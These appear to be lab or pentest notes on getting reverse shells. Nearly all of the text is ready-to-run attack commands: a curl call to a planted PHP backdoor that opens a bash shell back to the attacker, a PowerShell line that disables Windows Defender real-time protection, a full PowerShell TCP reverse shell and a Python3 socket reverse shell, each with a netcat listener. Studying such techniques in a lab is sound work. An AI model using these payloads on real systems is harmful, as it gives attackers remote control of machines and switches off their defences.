A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.

## Reverse Shell on Pippin

Command:
````
# on attacker
nc -nlvp 449

# On target
curl "http://10.0.5.25/upload/simple-backdoor.php?cmd=bash+-i+>%26+/dev/tcp/10.0.17.34/4449+0>%261"
````

## PS Reverse Shell

### Turning off Windows Defender in PS
````
Set-MpPreference -DisableRealtimeMonitoring $true
````

Run in cmd:
````
# on attacker (kali)
nc -nlvp 449

# Run in cmd
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.34',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
````

## Python3 Reverse Shell
[Source: Reverse Shells 101: Gaining Shell Access with Python and Bash](https://medium.com/@kiptryin/reverse-shells-101-gaining-shell-access-with-python-and-bash-61faf539a822)

Command:
````
python3 -c 'import socket,subprocess,os; s=socket.socket(); s.connect(("10.0.17.34",4449)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); subprocess.call(["/bin/sh"])'
````
